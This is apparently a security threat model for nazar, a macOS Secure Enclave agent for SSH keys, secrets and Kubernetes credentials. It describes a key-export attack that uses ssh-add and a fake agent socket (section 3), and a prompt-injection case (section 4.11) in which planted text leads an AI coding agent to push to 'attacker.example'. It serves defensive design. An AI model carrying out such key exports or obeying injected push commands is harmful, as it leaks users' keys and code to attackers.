# nazar threat model

This is the long version of the threat model in the [guide](GUIDE.md#threat-model). The
authoritative design is [the spec](design/nazar-design.md) (section 8 for
the threat model); the measured facts it relies on are the spikes of spec section 11, and what
only a person can confirm is listed in spec 10.1 (attended checks). Where this file and the
spec disagree, the spec wins.

Scope: Phase 1, the `ssh` module, and from Milestone 8 how `secrets` are stored and which rules
decide a request for one (4.1, 4.4, 4.6, 4.8, 5.9, 5.11), and from Milestone 12 the `k8s` module's
`ca-cert` credentials (4.4, 4.6). The rest of the `secrets` module and the later `k8s` providers are
noted where they change the picture; the secrets design's section 10 and the k8s design's section 10
are their full lists.

Sections 1 to 6 describe macOS. Linux is a preview and weaker: [section 7](#7-linux-preview).

## 1. Assets

| Asset | Why it matters |
|---|---|
| SSH private keys | Log in to servers and GitHub, sign git commits and tags |
| Secret values (Phase 2) | API tokens and the like; each sealed to its own Secure Enclave key, kept in the Vault |
| The approved config | Decides who may use which key, and how easily |
| Remembered approvals | Let callers sign without a prompt until they end |
| Pins: `app:` team IDs | Make app matchers unfakeable |
| The audit trail | Answers "what touched my GitHub key this week?" |

## 2. Attacker model

**In scope**

- **Malware or a compromised tool running as you**, without root. It can read and write your
  files, start processes, open sockets, run `ssh-add`, open terminal windows with
  `open -a Terminal`, and edit `~/.nazar/config/config.yaml`.
- **A remote host you connect to with agent forwarding** (`ssh -A`), which can send sign
  requests through the forwarded agent.
- **An AI coding agent or script doing more than you meant**, for example Claude Code running a
  command that uses a key you didn't expect it to use.
- **Theft of backups, disk images or a copy of your home folder.**

**Out of scope**

- Root or kernel compromise.
- Physical attacks on the Secure Enclave.
- Someone who knows your Mac password, or holds your unlocked Apple Watch, and is at your Mac.
- What a server does with the access a key gives.

## 3. The attack that motivated nazar

A passphrase saved in the Keychain (`ssh-add --apple-use-keychain`) protects the key file only
at rest. Verified on macOS 27, with a throwaway key and nothing else running:

1. The attacker starts its own agent on a socket it controls.
2. It runs `SSH_AUTH_SOCK=<its socket> /usr/bin/ssh-add --apple-load-keychain </dev/null`,
   with no terminal, no `SSH_ASKPASS` and no `DISPLAY`.
3. `ssh-add` reads the passphrase from the Keychain without a dialog, decrypts the key file and
   sends the full private key to the fake agent (`ADD_IDENTITY`).
4. The fake agent signs with it; `ssh-keygen -Y verify` accepts the signature.

`security find-generic-password` couldn't see the stored passphrase at any point, so an audit
with `security` would miss it.

A Secure Enclave key has no key file for `ssh-add` to decrypt, so this attack has nothing to
export. nazar's agent also refuses `ADD_IDENTITY`, `REMOVE_*`, `LOCK`/`UNLOCK` and unknown
extensions, so nothing can load keys into it or remove them.

## 4. What nazar protects against

### 4.1 Key theft

Keys are created with CryptoKit inside the Secure Enclave and never leave it: not to disk, not
to memory, not to the caller. A key's `dataRepresentation` is an encrypted handle that only this
Mac's Secure Enclave can use.

**Handles are still sensitive.** Phase 0 (S5) showed that *any* process on the same Mac can sign
with a handle created without user presence: a different ad-hoc-signed binary signed in 6 ms
with no prompt, bypassing nazar entirely. So handles are **never stored as plain files**. They
go in a login Keychain item whose access list trusts only the agent, `nazar-agent`, by its
signature (4.10). Otherwise malware could read the handle and use a `dialog`- or `none`-gated
key directly, skipping nazar.

**Checked by hand** (spike S5, spec 10.1; 0.1.1, Developer ID, 7 Nov 2026): that access list
is the *whole* protection for `dialog`/`none` keys, and it holds. Another process (`security
find-generic-password`) reading the item gets a Keychain dialog, never the value silently; a
user who clicks Allow gives that process the handle, so only keys whose gates are all
`login`/`block` (section 4.8) stay safe then. Another process can delete or replace the item
without a dialog: the key is destroyed (nazar can't read the replacement and reports it), never
stolen. A planted item is not trusted; a locked keychain fails without an unlock dialog. See
also 5.11.

**Secrets (Phase 2, Milestone 8)** are stored the same way, in one Vault item each
(`secret/<name>`): the handle of the secret's own Secure Enclave key-agreement key and the value
sealed to that key with HPKE (RFC 9180, Go's `crypto/hpke`). No file is written, plaintext or
sealed. A copy of the Keychain database taken off this Mac opens nothing; the item is as
sensitive as an ssh key's handle, for the same S5 reason, and secret keys have no Secure Enclave
user presence yet (4.8), so the access list is their whole protection against another process
(5.11).

**Kubernetes credentials** (Milestone 12, `ca-cert`) are never stored. Each context has a
certificate authority whose P-256 key lives in the Secure Enclave and never leaves it (its
handle and certificate are in the Vault item `k8s-ca/<context>`); every allowed request gets a
fresh client certificate for a throwaway key, valid `ttl_cert` (15 minutes by default). What can
be stolen from disk, a backup or kubectl's memory dies with that certificate. nazar never
reads, copies or rewrites the kubeconfig's existing credential: `nazar k8s ca create`
adds a context, cluster and user of its own beside it, reading only the `contexts:` and
`clusters:` entries. That credential stays where the user keeps it, as strong or weak as before;
the one copy nazar makes is the `.nazar-backup-*` file of the whole kubeconfig it keeps beside it
(0600, the same content as the file it replaced) until the user deletes it. The context's
identity is `<user>-nazar` with no groups, given its role by a ClusterRoleBinding the user can
delete; `system:masters`, which bypasses RBAC and can't be revoked, is never minted by default.

### 4.2 Silent use outside an approved scope

Every sign request is resolved to a caller chain, matched against the key's rules, and needs a
remembered approval or a fresh gate. Callers no rule matches fall to the key's own gate or
`defaults.fallback`, which is `gate: block`: refused at once, with a warning window that has
**no allow button**.

- **Peer identity** comes from the socket's audit token (`LOCAL_PEERTOKEN`), not a bare PID,
  so a recycled PID can't impersonate the original.
- **Unknown chains** (no GUI app found, for example an ssh `ControlPersist` master that has
  detached to `launchd`) are matched by `apps: [any]` or `apps: [unknown]`, never by `app:`, and by a
  `signed:` matcher only for a process that is in the chain (a chain cut off before
  `launchd` not even that). They are **never** covered by a remembered approval,
  and get a dialog with an **Unknown app** header that names the process that matched, unless
  the rule is `gate: none` (for `any`/`unknown`, `config check` warns: every program can then
  use the key without a prompt; each use is still logged). What the `signed:` match
  concedes is 5.12. An app found
  only through macOS's "responsible process" lookup is shown for information but is not an
  identity: it never matches `app:`/`signed:` and nothing is remembered under it.
- **A caller is offered only the keys it may use** (Milestone 7, spec 5): `REQUEST_IDENTITIES`
  lists the keys whose policy for the chain is not `block`. ssh and `ssh-keygen` never ask to
  sign with a key the agent did not list, so a program outside a key's rules stops at the
  listing; one that asks to sign with a withheld key anyway (its public key is readable in
  `~/.nazar/keys`) is judged and blocked like any other request. Hiding is not the
  gate, and it leaks nothing: the public keys are on disk for anyone running as the user.
- **A tab whose app restarted keeps its app** (Milestone 7, spec 4.1 step 3): iTerm2's tabs
  live on under its helper `iTermServer` when iTerm2 updates and restarts, and a helper nazar
  saw directly below iTerm2 then stands for the iTerm2 running now, with the tab's own
  session. What that can and cannot be made to do is 5.14.
- **Approvals are per rule, per receiver, and per destination or kind of signature**
  (Milestone 7, 4.11). Approving Claude Code's rule in a tab doesn't approve an `apps: [any]`
  rule in the same tab; approving a login to github.com there doesn't approve a login to any
  other server, nor git signing.
- **An approval given to a tool is that tool's run** (Milestone 7, spec 4.1 step 4): when a
  `scope: session` rule was satisfied by a non-Apple `signed:` process below the
  tab's shell (Claude Code), the approval is keyed by that process (PID and start time) and
  watched like a shell. It covers what the run starts, a nested `claude -p` included, and
  nothing in the tab outside it: a second `claude` in the tab, or one a script in the tab
  starts, asks again. It is never wider than the tab's approval was.
- **Approvals end** when the tab's shell exits (`session`), or the tool's process for an
  approval given to a run, the app quits (`app`), `expire` runs out (compared on wall-clock
  time, so a Mac asleep overnight doesn't stretch an 8h approval), or you run `nazar revoke`.
  They live only in memory and never survive a restart.

### 4.3 Callers pretending to be an allowed app

Only matchers that can't be faked by name can appear in `apps:`:

| Matcher | Checks | How it can fail |
|---|---|---|
| `signed: {team, id}` | Code-signing team ID and signing identifier, on **any** process in the chain, ancestors included | It names a publisher's binary, not an intent: if that binary runs arbitrary commands (an AI coding agent, an interpreter, a task runner), everything it runs, and anything that can start it, is covered (5.12) |
| `app: <bundle id>` | Bundle ID, plus the team ID pinned when the config was approved (from the installed app's signature) | An unpinned bundle ID matches nothing; a team mismatch doesn't match and is noted |
| `path: <file>` | The executable the kernel reports for **any** process in the chain (never argv[0]), against the rule's path with its symlinks resolved at that moment, or the path as written. No hash is pinned | Whoever can write that file, or a folder above it, gets the rule: under `/opt/homebrew` that is **every program running as you**. Narrower than `unknown`, weaker than `signed:` |

There is no `name:` matcher. `path:` is for an unsigned program with no signed app or tool above
it (a Homebrew daemon launchd starts: ad-hoc, no team ID, so `signed:` can't name it). A path
rule is only as safe as who can write that file: a program of yours that replaces
`/opt/homebrew/Cellar/<formula>/…/bin/<x>`, or repoints the `opt/` link, runs as that program
and gets its rule, silently under `gate: none`. `nazar config check` warns about every `path:`
whose file or folder you can write. It is still narrower than `unknown`, which any program can
reach by leaving its chain. Resolving symlinks each time keeps a rule on the `opt/` link working
after `brew upgrade` without a re-trust step, which is what a hash pin cost before: the
pin added little, since whoever could replace the file could also run the pinned binary with
inputs of their choosing. A config approved while `path:` matched nothing is held without its
`path:` matchers until it is approved again (spec 4.8), so the upgrade loosens nothing by
itself: what was approved under the new meaning is recorded in a vault item of its own, never in
the config, which any process of the user could have written while a new `path:` rule needed no
approval. `command:` (an exact argv that nazar itself starts) exists only for `to:` receivers in
the `secrets` module.

### 4.4 Easy rules that would mean "everyone"

Shells, `login`, interpreters and other system binaries are in almost every caller chain. So
`gate: none` (silent) accepts `app:` matchers, `signed:` matchers whose team isn't Apple,
`path:` matchers outside the system volume, and
`any` / `unknown`, which say "every program" outright and get a warning: that is the user's
choice. Any Apple-signed matcher, and any `path:` under `/System`, `/bin`, `/sbin` or `/usr`
(outside `/usr/local`), is rejected under `gate: none` by
`nazar config check` and by config loading. They remain allowed under `login` and `dialog`,
which still put a person in the loop. Restricting the matcher kinds removes the mistakes that
come from *Apple's* ubiquitous binaries; blocking individual binaries would always miss one. It
does **not** catch a non-Apple interpreter or tool that runs arbitrary code (python.org Python, a
signed Node, Claude Code): a `gate: none` rule on such a `signed:` matcher silently covers every
script it runs, and nazar can't tell. That is left to you; see 5.12.

A secret's value leaves nazar, so its rules are stricter (Milestone 8): `apps: [any]` or `unknown`
under `gate: none` is refused, not warned about. A silent secret rule names an `app:` or third-party
`signed:` matcher, and it covers every child of that app, with any delivery method and with or
without `to:`. nazar can't tell one child from another: under a silent rule for Claude Code, its
Bash tool and any script that runs (an npm install script, say) get the value with no prompt, and
a value on stdout goes wherever that program sends it. Programs outside the app stay refused, and
adding the rule asks for approval like any other loosening. Accepted
risk for `nazar run`: `npx` picks what it runs from the registry and from files the user can edit, so a
compromised package version gets the key with no dialog. The dialog gave little against that
anyway: it showed the same command line for the bad version as for a good one.

A Kubernetes context's credential leaves nazar too (Milestone 12), so its rules have the
secret's stricter rule: `apps: [any]` or `unknown` under `gate: none` is refused. Its rules are
judged on whoever ran the program that asks (kubectl, helm, k9s …), never on that program: a
rule naming kubectl is refused, since it would let every program kubectl runs (a `kubectl-<name>`
plugin anyone can put on PATH) pass.

There is no list of client programs (since 2026-10-31; k8s design 2.1, "no client list"). As
for an SSH key, the caller chain is the boundary: whatever program runs the plugin, identified by
its code signature, receives the credential when the chain above it passes the rules. A program
outside every allowed chain gets nothing, whatever it runs; a program inside one could use the
cluster through kubectl anyway. What that gives up: any program in an allowed chain (a script
Claude Code runs under a rule for Claude Code, say) can hold a certificate itself, for at most
`ttl_cert` (15 minutes by default), and use or send it from there, where a client list made it go
through kubectl. Approvals stay per program (the receiver is part of the key), so one given to
kubectl in a tab does not cover helm there. The stdout check (5.16) still keeps the credential
from a file, a terminal or any process but the one that ran the plugin.

### 4.5 Faking an approval

- **`login`** is LocalAuthentication `deviceOwnerAuthentication`: Touch ID, Apple Watch or Mac
  password. An ordinary process can't answer it.
- **`dialog`** shows **Deny** and **Allow** buttons. Allow is greyed out until the dialog has
  been the focused window for 1 second, and greys out again whenever focus leaves it, so a
  click or typing aimed at another window can't approve. Only a click from a real mouse or
  trackpad counts: posted clicks are ignored (and counted on screen), an Accessibility press
  never counts as Allow (the button refuses `AXPress`, and a press that reached its action
  anyway carries no hardware mouse-down, so it is ignored and counted like a posted click), and
  no key presses a button (Esc denies). Secure Event Input is on while it's shown. **Caveat:**
  telling hardware clicks from synthetic ones on macOS 27 is still being verified (spike S4, at
  risk): a poster can set the event's source PID to 0, and
  whether WindowServer overwrites it is unknown. If it doesn't, a process with the Accessibility
  permission alone could click Allow once it's enabled. macOS asks you before granting
  Accessibility. The earlier random-key dialog also needed Screen Recording to read the key; the
  buttons don't have that second hurdle.
- **Residual: a window drawn over the dialog (UI redress).** Any process of yours can open a
  window of its own, without any permission, and place it over the nazar dialog: a transparent or
  look-alike overlay that leaves a hole over Allow, or a fake "Continue" button where Allow will
  be, so that your own, genuine click lands on Allow while you believe you are clicking
  something else. The click is real hardware input, so the hardware check doesn't catch it. The
  1-second arming (Allow counts only after the dialog has been the focused window for 1 second
  without a break, and the clock restarts whenever focus leaves it) narrows this: an overlay that
  takes focus disarms Allow. It doesn't remove it: a non-activating overlay can sit above the
  dialog while the dialog keeps focus. Read the dialog before you click, and prefer `login`
  (Touch ID / password, drawn by macOS) for keys that matter.

### 4.6 Malware editing the config

The config is an ordinary file in your home, so malware could add a rule for itself. nazar
therefore keeps the **last approved config** active and treats the file as a proposal:

- Edits are validated and classified. Changes that **loosen** anything (new rules or apps,
  weaker gates, a new `app:` pin, moving the agent socket, `audit.args: none`) are staged; nazar
  shows the diff and asks for the `login` gate, never `dialog`. Until then nothing changes.
- Classification is semantic, because under first-match rules removing or reordering a rule can
  let a looser later rule apply.
- Changes that only **tighten** apply at once.
- A `secrets:` entry is judged like a key: its rules by the same first-match proof, and a
  delivery method added to its `deliver:` list loosens. A method or field this version does not
  build yet is refused by name, so it can't be approved now to work after an upgrade, and the
  default `deliver` never grows.
- A `k8s:` context is judged like a key too (Milestone 12), and on top any change to its
  `cluster` (which re-points the credential at another server), its `identity`, its
  `credential`, a leftover `clients:` line removed (such a context is off: refused to every
  caller, while the rest of the config stays in force), and a longer `ttl_cert`, loosens
  whatever its rules say; a context added loosens even when it
  blocks everyone, so one removed and added back can't change those silently. An approved
  change of any of them also ends the approvals given for the old credential. Fields of later
  k8s providers are refused by name. `nazar k8s ca create` makes a context's CA and writes its
  entry on one login prompt that shows each, its identity and its cluster (the server, the CA's
  whole fingerprint as openssl prints it on the node, the TLS server name and proxy), makes
  nothing if `config.yaml` changed while the prompt was open, and undoes the earlier steps when a
  later one fails. It pins no program. The server's CA it pins is the one the user saw as a fingerprint at the terminal, or,
  without a terminal, the one of the kubeconfig cluster with exactly the server given (several
  that differ are refused); a kubeconfig any process of the user can write, or a pty that looks
  like a terminal, could name a false server or CA either way, so the prompt is the check: it
  shows them, and check 2 then holds kubectl to them. The kubeconfig's temp file, a whole copy
  of it, is removed if the CLI is interrupted while the prompt is open. `nazar k8s rule add|set|remove` (Milestone 13) edits a context's rules
  with the code that edits a key's, so a loosening is staged and waits for the login gate; it
  edits only a context the approved config has, never its own gate, cluster, identity or
  `ttl_cert`, and never a `to:` (the CLI, nazar-agent, the edit and the parser each refuse
  one). A rule edit of nazar's own that loosens access is written only with
  `--allow-loosen-access`, and the CLI then sends at once the `config apply` bound to it, so the
  one prompt lists exactly what loosens and the audit line names the caller; without the flag
  nazar-agent classifies the edit first and refuses it with those same lines (exit 2), writing
  nothing and prompting nothing.
- `nazar trust --app`, `ssh-key create` and `ssh-key delete` need the same authentication.
- A missing or unknown `apiVersion`/`kind` is refused; nazar never guesses at a schema.
- Each field has one shape and one meaning (`apps:` and `to:` are always lists; no `to: [any]`;
  Apple's team only as `apple`; `scope` and `expire` only where they do something). The rewrite
  of an older file (spec 4.8) runs at nazar-agent's start and gives a process that can write
  `config.yaml` nothing: the approved config is rewritten from the vault's own item, never from
  the file, and kept only when it means exactly the same; the file's rewrite is then judged like
  any edit, so a file that was not the approved config stays a proposal. A team written `Apple`
  matched nothing and `apple` matches Apple's programs, so it is never rewritten: the approved
  config keeps it (still matching nothing) and the file stays invalid until you fix it, a fix to
  `apple` asking for Touch ID like any loosening.
- Repeated edits can't flood you with prompts: prompting is throttled, and a refused
  `config apply` is audited with its caller.

The CLI never prompts on stdin and has no way to approve on its own: an agent can inspect,
propose (a loosening without `--allow-loosen-access` is refused, exit code `2`, and shown) and
tighten, but only the person at the Mac can open access. An agent that passes the flag puts
one throttled, audited prompt on the screen, listing exactly what the change loosens, that only
the person can pass: the same prompt `nazar config apply` already gave any process, and no more
(the earlier distinction by terminal was bypassable with a pseudo-terminal anyway). That agents
print the command rather than run it is policy, in AGENTS.md; nothing is decided in the CLI: it
sends the same requests any process could.

### 4.7 Forwarded agents

A remote host you `ssh -A` into can send sign requests through the forwarded socket.

- Forwarded requests **never use or create a remembered approval**, even inside an approved tab.
- Under `gate: none` they get a **one-time `dialog`** instead of going through silently.
- Session-bind is checked as OpenSSH's `ssh-agent` does: a bind that doesn't parse or verify, a
  duplicate session ID, or one past the bind limit marks the connection, and it then signs
  **nothing**.

**Condition:** nazar knows a connection is forwarded only because the *local* ssh client told it,
with a `session-bind@openssh.com` extension whose `is_forwarding` flag is set (OpenSSH 8.9 and
later do this). A forwarding client that sends no session-bind at all (OpenSSH before 8.9, Go
`x/crypto/ssh`, Paramiko, some IDE-embedded SSH clients) looks like a local caller: its requests
are judged by the local tab's chain and can use that tab's remembered approvals, and `gate: none`
stays silent for them. nazar can't detect forwarding any other way; the agent protocol carries no
other hint. If you forward agents with such a client, give the key `scope: use` **and no
`gate: none` rule**: `scope` only matters for gates that prompt, so a `none` rule stays silent for
these requests whatever the scope.

### 4.8 A compromised nazar process

A key's Secure Enclave access control is **fixed once, when `nazar ssh-key create` makes it**, from
the config entry the key gets (spec 4.5; since Milestone 7 `create` takes no gate). When every
policy that can reach the key is `block` or `login` with `scope: use`, and at least one is `login`
with `scope: use`, the key is created with `.privateKeyUsage` + `.userPresence`, so **the chip
itself** refuses to sign without your authentication, even if the nazar process is compromised;
otherwise it is created without. The entry `create` writes for a name without one (the key's own
`gate: block` plus a `login` / `scope: session` rule for the terminal it was typed in; `block`
alone from Nazar UI.app or an unknown chain) never gives presence: a chip-protected key is a
deliberate choice, `nazar ssh-key create <name> --always-ask`. Its entry is the key's own `gate:
block` plus a `login` / `scope: use` rule for the terminal (no terminal: `gate: block` alone, as
without the flag, so the flag never widens who may ask for the key), and the key gets presence
whenever every policy that can reach it is `block` or `login` / `scope: use`; nazar-agent checks
that before it shows the prompt (`createAuth`). For a name that already has an entry,
`--always-ask` never rewrites it and is refused unless every policy of that entry already fits.
The flag is only a request: the agent writes the entry and decides, and the CLI reports an error
if the key came back without presence (an older agent ignores the argument; the key it made then
has to be deleted by hand). Rules you add later, and their `scope`, don't change the key; only
re-creating it does (`core/daemon/sshkeys.go`, `sshKeyCreate`; `config.NeedsUserPresence`).
`ssh-key list --json` says `userPresence` from the key's vault record, written with the access
control the key was created with, not from config.yaml. Whether the key works while the Mac is
locked is fixed at creation the same way (`whileLocked`; 5.17).

What the chip guarantees is narrower than "this signature was authorised": LoginGate's
authentication is not bound to one key, and the chip honours an authenticated LAContext for 6–10
minutes (S1), so a compromised nazar holding any recent authentication (from a `config apply`, a
secret or a create prompt, say) could sign with a presence key in that window. An honest nazar
asks on every use; a compromised one can sign only within minutes of a Touch ID you gave it.

Scope matters for how it feels, not for whether it applies: Phase 0 (S1) showed the chip reuses
one authentication for a few minutes (at least 6, fewer than 10), not for a terminal session or
an app's lifetime. So on a presence key whose rules use `login` with `scope: session` or `app`,
nazar remembers the approval but the chip asks again every 6–10 minutes anyway. Spec 4.5 was
amended after S1 so that chip-level presence is used only for `login` + `scope: use` keys,
leaving `session`/`app` to nazar's own memory; since Milestone 7 `ssh-key create` follows it
(the entry decides), as the re-creation advice below already did.

Because presence is fixed at creation, the config can drift away from it. `nazar config check` and
`nazar status` compare each key's recorded policy with the gates the config now gives it, and warn
in both directions (`core/daemon/keyadvice.go`):

- **Created with presence, now reachable by `dialog` or `none`** (a rule, the key's own gate or
  `defaults.fallback`): requests that land on such a gate **fail closed**. The chip refuses to
  sign without authentication, so they get neither the dialog nor a silent signature, and the
  audit line says `key requires the login gate (it was created with Secure Enclave user
  presence)`. The warning says to re-create the key without user presence.
- **Created without presence, now only `block` or `login` with `scope: use`**: the warning says
  the key could be re-created with presence. Keys with `login` + `scope: session`/`app` aren't
  suggested, per S1.

Keys a `dialog` or `none` gate can reach are created without Secure Enclave user presence
(`Config.NeedsUserPresence`); nazar's own gate is their only check (and their handle's Keychain
access list, 4.1). That is a choice the key's rules make when it is created (the create prompt's
last line says `Touch ID on every use, enforced by the chip: …` or `Secure Enclave user
presence: off`, and the README says what decides it), so `config check` no longer warns about it
on every run (a warning about a deliberate choice read as a problem);
it still warns when a key's protection and its gates disagree. Since Milestone 7 nazar's own
edits (`rule add`, `rule set`, `ssh-key set`) that would give a user-presence key a gate it
cannot serve are refused outright (`<name> asks on every use (enforced by the chip); create
another key for a looser rule`), whether or not the edit loosens access when it is made: a rule
added behind another that shadows it is refused too, or removing the shadowing rule would
uncover it with one routine approval (security review of `--always-ask`, finding 1). So the
disagreement can only come from a hand edit you approve with `config apply`. Then a `dialog` or
`none` request fails at the chip, and a `login` rule with `scope: session` or `app` signs without
a prompt only for the minutes the chip honours the approval it remembers.

**Secret keys have no Secure Enclave user presence** (Milestone 8): spike S13 has not shown that
`KeyAgreement` honours a reused LAContext as `Sign` does, so every secret key is created
without it, whatever its gates. A compromised nazar process can therefore open every secret;
nazar's gate and the Vault's access list are the protection (secrets design 3.5).

**Kubernetes CA keys have no user presence either** (Milestone 12): a compromised nazar-agent can
mint certificates for every context while it runs, each valid at most `ttl_cert`. Rules that allow
a dialog or a session would make a user-presence CA unusable, and a new CA means adding it to
the cluster again, so the choice is left for later (k8s design 6.1).

### 4.9 Unexpected callers going unnoticed

Blocked callers get a warning window showing who tried (the full chain, command and folder) and
what for, deduplicated per caller and target with a counter. Every request, allowed or not, is
one line in the macOS unified log (subsystem `dev.nazar`, category `audit`, `default` level).
The log store is owned by root, so an entry once written can't be edited or erased without root
(`log erase` needs root). Reading it needs an admin account (spec 4.6).

Since Milestone 7 a caller outside every rule is reported when it asks which keys it may use,
which is where ssh and `ssh-keygen` stop once the agent lists none (4.2): one blocked audit line
per key, `operation="list keys"`, and the warning, per key. A caller with a rule for some key is
offered those and told nothing about the rest, in the list, on screen or in the log: it didn't
ask to use them, and if it asks to sign with one anyway that request is reported like any block.

That is **not** a tamper-proof audit trail, in two ways:

- **Forgery.** The unified log accepts an entry under any subsystem from any process.
  `nazar log` therefore keeps an entry only when the image that wrote it is the agent's own
  executable: today's build (by its Mach-O LC_UUID) or an earlier build that ran from the same
  installed path (Milestone 5; the log names each image by the path it first ran at, and records
  no signature, so this is the one check that goes by path). What still passes: a program built
  to carry the LC_UUID of a build of the agent that ran from that path, and a program run from
  that path itself (which could replace the agent outright). Console.app and `log show` show
  every entry, forged or not. A forger can't *remove* the real line about its own request, but it
  can bury it in plausible noise or plant lines blaming another caller. Since Homebrew installs
  every version into a new folder, `nazar log` after an upgrade no longer shows what earlier
  versions wrote (they ran from another path); `log show` still does.
- **Flooding.** Retention is by size and age (5.8), so a process that writes enough log traffic,
  under any subsystem, makes real entries age out sooner. nazar can't prevent that.

### 4.10 Identity is the signature, not the path

Milestone 6 (spec 4). Three checks decide which program is nazar's, and each goes by code
signature (a designated requirement: signing identifier and certificate), never by where the
program is:

| Who checks | Whom | Requirement |
|---|---|---|
| The agent's vault | its own Keychain items | the item's access list names the agent's own requirement (`AppIdentity`: requirement only; the recorded path is for messages) |
| The `nazar` CLI | the control socket's listener | team-signed CLI: `identifier "dev.nazar.agent"` signed by the CLI's own team (`anchor apple generic`, leaf OU); ad-hoc CLI: exactly the agent bundle it ships in (its cdhash) |
| Nazar UI.app | the CLI it runs | team-signed UI: `identifier "dev.nazar.cli"` of the UI's own team; ad-hoc UI: exactly the CLI build it pins (`NazarDevCLICDHash`) |
| nazar-agent (Milestone 8) | the control peer of a command that returns a secret's value (`secret.get`, `secret.helper`), or a run plan for one (`secret.run`, M10) | the UI's rule: `identifier "dev.nazar.cli"` of the agent's own team; ad-hoc agent: exactly the CLI build whose cdhash `make agent` compiled into the agent's code (`devCLIPin`). Checked by the connection's audit token on the agent's side, per request, and held to the peer of the resolved caller chain; same user is not enough. None of these checks requires the hardened runtime or refuses `get-task-allow` on the peer (every build nazar makes signs with the hardened runtime and no entitlements). **Known limit:** the token names the last process to touch the client socket, so a same-user process that shares the connection with a genuine CLI (an inherited descriptor, or the CLI exec'd over the process that connected) and stops it can pass the check and read the reply; a pass means "the process the token names is the genuine CLI", as for the CLI's check of the agent (codesign package doc). Closing it needs a per-message kernel identity (an XPC/Mach channel for value commands). A check of every process holding the connection does not close it: a reference to a socket can be held outside every descriptor table, where `proc_pidinfo` does not see it (M9-01, dropped). For git's credential helper (M8-04) the receiver check proves the CLI's parent, not where its stdout goes: whoever runs git with a helper command of its choosing gets the token, as with `GIT_TRACE_CURL` (secrets design 10) |

So a move or an upgrade keeps the keys (the same signature at another path is the same
program), and a binary at the trusted path with another signature is refused (pinned by tests:
`IdentityBySignatureTests`, `TestSameSignatureAtAnotherPathIsTheSamePeer`,
`TestAnotherSignatureAtTheSamePathIsRefused`, `VerifiedRunnerTests`, and on real processes with
the real kubectl, for check 0, `TestNazarK8sRealKubectl`). What
follows from it:

- **An app that updated itself while it runs is still that app (macOS).** Security.framework reads
  a program's signing information from its file and compares the file with the running code, so a
  replaced or removed file leaves it with no answer. For callers in a chain, and only then, nazar
  uses what the kernel recorded when the program started: valid, not ad hoc, not debugged, signed
  with a certificate Apple issued (the kernel's validation category is Developer ID or App Store),
  and the team and identifier. No change on disk touches that record, so a program that starts and
  then puts the genuine app's file in its place is still seen as itself and matches nothing. The
  team ID alone is not enough: whoever signs a program writes that field. Code that fails for
  another reason (tampered with) is not looked up, and the cdhash stays empty, so `nazar run`'s
  pins don't match. The kernel is asked through `csops`, which is not in Apple's SDK: if it goes
  away or answers in another shape, such an app matches no `signed:` or `app:` rule until it is
  restarted, and nothing else changes (`KernelCodeTests`).
- **Anyone who can sign as the team is nazar.** That is the publisher (Developer ID) or, for a
  developer's own builds, their Apple Development certificate. A malicious build signed by the
  publisher is trusted like the real one (section 6).
- **Two signatures are two programs.** Every ad-hoc build, the old `Nazar.app` (bundle id
  `dev.nazar`) and moving between an Apple Development build and the Developer ID release all
  change the requirement: the new agent can't read the old one's Keychain items, nor delete
  them, and says so (`nazar status`): the user removes each with the `security
  delete-generic-password` line it prints, and keys are re-created once (`nazar ssh-key create`,
  under the entry and rules already approved). That line gives nothing away: it removes one
  item, named by a plain-word account, that the agent could not use; you can always remove an
  item of your own keychain (Keychain Access, `security`), and the key that replaces it is
  created behind the login gate. Nothing is ever read, changed or deleted automatically.
- **The UI checks the running CLI, not the file.** It starts the CLI suspended, checks the
  process's code against the requirement and only then lets it run, so a file swapped in after
  the locator looked at it is killed before its first instruction.
- **The CLI no longer trusts by path.** An ad-hoc CLI outside an agent bundle trusts no agent
  (it used to fall back to whatever the LaunchAgent plist named, a file any process of the user
  can rewrite).
- **The agent follows the path launchd starts it by** (spec 12). Under Homebrew that is a link
  in `$(brew --prefix)/bin`, which any process of the user can move: the agent then exits and
  launchd starts what the link names, and when the link and the agent's file stay gone for five
  minutes the agent removes its own LaunchAgent. That is nothing new: the same process could
  rewrite the LaunchAgent plist or kill the agent. A program started that way is not the agent
  to anyone: the CLI, the UI and the Keychain go by signature, so it gets no key and no trust.
- **A Kubernetes credential goes only to the genuine CLI** (Milestone 12): `k8s.credential` is a
  value command, checked like `secret.get` (check 0 of the k8s design). The CLI ignores the
  environment a kubeconfig's `env:` block can set: it dials the control socket in the home the
  user database names and checks the agent by its signature.

### 4.11 An approved tab steered to another destination

The case that motivates an agent guard most (Milestone 7): a Claude Code tab is approved for
`git push` to github.com, and something the agent reads (a README, an issue, a tool result)
makes it run `git remote add x git@attacker.example:… && git push x`, or sign a commit it was
not asked to sign. Before Milestone 7 the tab's remembered approval covered both silently.

- **A remembered approval covers one destination or one kind of signature** (spec 4.3): the
  approval key carries the server's **host key** as proved by the connection's verified
  `session-bind`, or the SSHSIG namespace, keyed apart from git commits and unrecognised data
  however it is spelled. The first login elsewhere, and the first commit signature, each get
  their own prompt, which says what the tab was already approved for.
- **The host key, not the name.** `~/.ssh/known_hosts` is the user's file; anything running as
  the user can write `github.com <attacker key>` into it. The name is for the dialog; the key
  decides. The dialog lists every name the file gives that key (up to four, then a count), so
  an alias added for a server does not hide the one the user typed; the caller's command line
  can move one of those names first but never adds one.
- **Only a proved host key counts.** A `session-bind` is recorded only when its signature by
  the host key verifies (4.7). A host key the userauth itself carries (`publickey-hostbound`)
  with no bind is the client's word: such a login is "unidentified", remembered apart from every
  proved server, and never rides on an approval for the server it claims. A replayed bind
  from a real github.com session can't be used for another session: the userauth must carry
  the bound session ID.
- **Logins with no bind at all** (clients that don't send `session-bind`, 4.7) are one kind,
  `login:unbound`, remembered on their own. They stay as weak as 4.7 describes: nazar can't tell
  one such server from another. Prefer clients that bind, or `scope: use`.

**Condition:** this narrows what an approval covers; it doesn't judge the command. A push to a
new remote still goes through once the user approves it, and anything inside the approved
destination (a push to a different github.com repository, a login to the same server as another
user) is 5.2.

### 4.12 A fake Kubernetes API server

Malware that edits a kubeconfig, or sets `KUBECONFIG`, can point the real kubectl at a server of
its own, hoping it gets a certificate the real cluster trusts. nazar records each context's
server, CA (a hash of the exact set of certificates), TLS server name and proxy in the approved
config, behind Touch ID, and refuses a request whose cluster differs, before any rule or prompt,
with the block warning (check 2). A request with `insecure-skip-tls-verify`, or without its
cluster info, is refused too. What check 2 reads is the cluster info kubectl hands the plugin;
a wrapper can forge it, but the credential then still reaches only kubectl (5.16).

### 4.13 An AWS credential for the wrong program or the wrong role

